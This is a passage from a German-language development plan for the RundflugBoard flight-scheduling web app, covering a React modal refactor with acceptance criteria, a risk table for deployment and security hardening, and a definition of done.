  - [ ] Dieselbe Datei in Excel geöffnet: Umlaute korrekt (BOM), Spalten korrekt getrennt, Ø-Spalten weiterhin als Zahl formatiert.
  - [ ] `npm test` grün.

### AP10 — DetailModal: `GroupRow` hoisten, Sperrzeit-Feedback, toter Code (Befunde 7, 13, 12)
- **Aufgabe:** (a) `GroupRow` aus dem Render-Body von `DetailModal` auf Modulebene ziehen und alles, was sie heute aus dem Closure zieht (`ac`, `cap`, `onPrint`, `onRemovePassenger`, `onMoveGroup`/`setMoveFor`, `onTakeoff`, `onLand`, `onCancel`, `canDispatch`, `canOperate`, `canBook`), als Props übergeben. (b) `addBlk` (Z. 1383–1388) gibt bei Ende ≤ Start eine Inline-Fehlermeldung aus, statt still nichts zu tun; Text nennt zugleich die Mitternachtsgrenze („Sperren über Mitternacht bitte in zwei Sperren aufteilen"). (c) Toten Pfad entfernen: `AddPassengerModal` (Z. 1155–1234), `addPassFor`/`setAddPassFor`, `handleAddPassenger`, die `DetailModal`-Props `onAddPassenger` und `onAdd`, `bookingFor`/`setBookingFor` sowie der ungenutzte Parameter `preselect` von `BookingModal`. **Ausdrücklich erhalten bleiben** `doAddPassenger` und der Pfad `BookingModal.onAddToGroup` — darüber läuft das Dazubuchen zu Backlog-Gruppen.
- **Abhängigkeit:** nach AP2 (gleiche Codestelle, `GroupRow`). Letztes Paket der Spur 1.
- **Betroffene Dateien:** `src/RundflugBoard.jsx` (Z. 1155–1234, 1367–1554, sowie Z. 523, 683, 754, 767, 897)
- **Akzeptanzkriterien:**
  - [ ] `GroupRow` ist auf Modulebene definiert; im Body von `DetailModal` existiert keine Komponentendefinition mehr (Sichtprüfung + `grep -n "const GroupRow" src/RundflugBoard.jsx` zeigt eine Definition außerhalb jeder anderen Funktion).
  - [ ] Fokustest: Detail-Modal öffnen, „Beladeplan"-Button per Tab fokussieren, 5 s ohne Eingabe warten → `document.activeElement` ist unverändert derselbe Button. (Vor dem Fix nach ≤ 1 s verloren.)
  - [ ] DOM-Stabilität: in den DevTools eine Passagier-Zeile als `$0` merken, 5 s warten → `$0.isConnected === true`.
  - [ ] Funktionsregression `GroupRow`: Passagier entfernen (mit W&B-Neuberechnung und der Fehler-Alert bei nicht bestandener Prüfung), „Beladeplan" drucken, „Verschieben", „Gestartet", „Zurück in Backlog", „Gelandet · frei", Überfälligkeits-Hinweis — alles verhält sich wie vorher, für aktive Gruppe und Backlog-Gruppe getrennt geprüft.
  - [ ] Sperrzeit: Eingabe 23:40–00:10 → sichtbare Fehlermeldung im Sperrzeiten-Block, **keine** Aktion an den Server (Board-Stand und `data/board.json` unverändert), Formularwerte bleiben stehen. Eingabe 14:00–14:30 → Sperre wird angelegt wie bisher.
  - [ ] Toter Code weg: `grep -nE "AddPassengerModal|addPassFor|handleAddPassenger|bookingFor|preselect" src/RundflugBoard.jsx` liefert keinen Treffer.
  - [ ] Dazubuchen funktioniert weiter: neue Buchung → Option „dazu zu <Gruppe>" bei einer Backlog-Gruppe wählen → Gruppe wächst um die Person, `totalKg`, `cg` und `seating` sind neu berechnet, alle verbundenen Clients sehen es.
  - [ ] `npm run build` läuft ohne Warnungen zu ungenutzten Importen; `evaluateWB`, `groupPassengers`, `groupWeights`, `UserPlus` sind entweder weiterhin verwendet oder mitentfernt.

## Risiken

| Risiko | Auswirkung | Gegenmaßnahme |
|---|---|---|
| Reducer-Änderung (AP1/AP2) erreicht Server und Browser nicht gleichzeitig — alter Tab schickt weiter die alte Payload | Client und Server rechnen unterschiedlich, Stände driften; bei AP1 wären es wieder verlorene Buchungen | Server-seitige Whitelist im Reducer statt bloßer Payload-Verkleinerung (alte Vollobjekte werden unschädlich); AP1 und AP2 in einem Release; konsoleH-Neustart **und** Strg+F5 auf allen Geräten laut README-Update-Routine; nach dem Deploy einmal alle Tablets neu laden lassen |
| Bestehende `data/board.json` verliert beim ersten Speichern nach dem Deploy Felder | Datenverlust in einem sicherheitsrelevanten Werkzeug | Vor jedem Release Kopie von `board.json` und `users.json` ziehen; explizites Altdaten-Kriterium in AP1; erste W&B-Speicherung nach dem Deploy mit `jq`-Diff kontrollieren |
| Migration in AP6 benennt ein produktiv genutztes Konto um | Jemand kommt am Veranstaltungstag nicht rein | Nichts wird gelöscht, nur umbenannt; einmalige `.bak`-Kopie vor der ersten Änderung; Warnung im Log und Audit-Eintrag; Migration bewusst **nicht** am Veranstaltungstag ausrollen |
| `TRUST_PROXY` wird in konsoleH vergessen (Default aus) | Rate-Limit zählt alle Nutzer auf einen Zähler (globale Aussperrung nach 8 Fehlversuchen) **und** HSTS verschwindet, weil `req.secure` false wird | Startlog nennt den Modus; README-Tabelle und Deployment-Checkliste mit `curl -I`-Prüfung auf HSTS; AP7 nicht kurz vor einer Veranstaltung ausrollen |
| Passwortwechsel mit altem Passwort blockiert einen Nutzer, der sein Passwort nicht kennt (geteilte Tablets) | Blockade im Betrieb | Der Admin-Reset für fremde Konten bleibt ohne altes Passwort möglich — das ist der dokumentierte Weg; Sessions anderer Geräte werden beim **Selbst**wechsel bewusst nicht gekappt (A3) |
| Lokale Schriften laden im Produktivpfad nicht (Basis-URL, MIME-Typ, Cache) | Board sieht anders aus als getestet; im schlimmsten Fall unleserliche Ziffern auf der Uhr | Vite-Asset-Import statt handgeschriebener Pfade; Abnahme ausdrücklich gegen `dist/` über den Node-Server, nicht gegen den Dev-Server; Fallback-Stacks in **jeder** `font-family`-Deklaration |
| `GroupRow`-Hoisting (AP10) verliert beim Umbau eine Closure-Abhängigkeit | Stiller Funktionsverlust in genau dem Modal, über das der Flugbetrieb läuft | Explizite Funktionsregressionsliste in den Kriterien (Entfernen, Drucken, Verschieben, Start/Land/Zurück, Überfälligkeit), getrennt für aktive und Backlog-Gruppe |
| Änderung der CSV-Escape-Regel bricht eine bestehende Auswertungsvorlage | Nacharbeit nach der Veranstaltung | Reine Zahlen bleiben unpräfixiert (A6); Spaltenreihenfolge, BOM, Trenner und CRLF unverändert; Abnahme in Excel **und** LibreOffice |
| Grundproblem bleibt: optimistisches Anwenden ohne Versionsstempel, „letzte Aktion gewinnt" | Auch nach AP3 sind kurze Divergenzen bei echt gleichzeitigen Taps möglich | Bewusst außerhalb dieses Vorhabens; AP3 macht Divergenzen wenigstens selbstheilend statt dauerhaft; Roadmap-Eintrag |
| Auch nach AP4 darf `dispatch` Gästedaten als CSV exportieren | DSGVO-Frage, die dieses Vorhaben nicht beantwortet | Nicht im Umfang, aber als offener Punkt an den Verein melden — die Exportbuttons sind kein Server-Recht, sondern rein clientseitig |

## Definition of Done
- [ ] `npm test` läuft grün und umfasst die Tests aus AP0, AP1, AP2, AP7 (`loginLimiter`) und AP9 (`csv`).
- [ ] `npm run build` läuft ohne Fehler und ohne neue Warnungen; die Anwendung wird anschließend **aus `dist/` über `npm start`** abgenommen, nicht nur im Dev-Server.
- [ ] `git diff package.json package-lock.json` zeigt keine neue Laufzeit- oder Entwicklungsabhängigkeit.
- [ ] Zwei-Browser-Rauchtest über den vollen Zyklus: Buchung (mit Ticket, Namen, Kind-Flag) → Backlog → Briefing (Beladeplan druckt) → Start → Landung; Statistik und beide CSV-Exporte enthalten den Flug; einmal in Dunkel-, einmal in Hell-Modus, einmal auf einem Tablet-Viewport.
- [ ] Rollen-Durchgang: für jede der fünf Rollen (`admin`, `dispatch`, `groundcrew`, `kasse`, `viewer`) ist protokolliert, welche Buttons sichtbar sind und dass kein sichtbarer Button eine serverseitige Ablehnung auslöst.
- [ ] Ein Test-Handprotokoll je Arbeitspaket liegt vor, mit Rolle, Browser, Ausgangswerten und Ergebniswerten (nicht „funktioniert", sondern die konkreten Zahlen aus den Kriterien).
- [ ] Eine `data/board.json` und eine `data/users.json` aus dem Stand *vor* den Änderungen laden nach dem Deploy fehlerfrei; Sicherungskopien beider Dateien existieren und sind außerhalb des Repos abgelegt.
- [ ] `data/audit.log` enthält nach dem Rauchtest die neuen Ereignisse `action_denied` und (falls migriert) `user_migrate`.
- [ ] README ist aktualisiert: Abschnitt „Tests", Abschnitt „Umgebungsvariablen" mit `TRUST_PROXY`, `TRUST_PROXY=1` in der konsoleH-Tabelle, Hinweis auf lokale Schriften unter „Sicherheit", Hinweis auf den Passwortwechsel mit altem Passwort unter „Zugang & Rollen", Hinweis auf die Mitternachtsgrenze bei Sperrzeiten unter „Gut zu wissen".
- [ ] Ein Commit pro Arbeitspaket, Stil und Sprache wie in der bestehenden Historie (`fix:` / `security:` / `chore:`, deutsche Beschreibung), keine Datei unterhalb von `data/` eingecheckt.
- [ ] Kein `console.log`-Rest und kein auskommentierter Code aus der Fehlersuche in den Diffs.

---

**Randnotizen (nicht anfassen, nur zur Kenntnis):**
- Die Versionsstände passen nicht zusammen: `package.json` steht auf `3.0.0`, der neueste Tag ist `v3.7.0` (HEAD liegt 5 Commits danach), und das README nennt `v3.6.1` ausschließlich als Abzweigpunkt des PHP-Branches. Nicht Teil dieses Vorhabens, aber vor dem nächsten Tag klären.
- Der pausierte Branch `php-webhosting` zweigt bei `v3.6.1` ab und enthält keine der Sicherheits-Härtungen — insbesondere **keinen** der hier geplanten Fixes. Wird nicht angefasst; falls er je reaktiviert wird, sind alle 13 Befunde dort erneut zu prüfen.
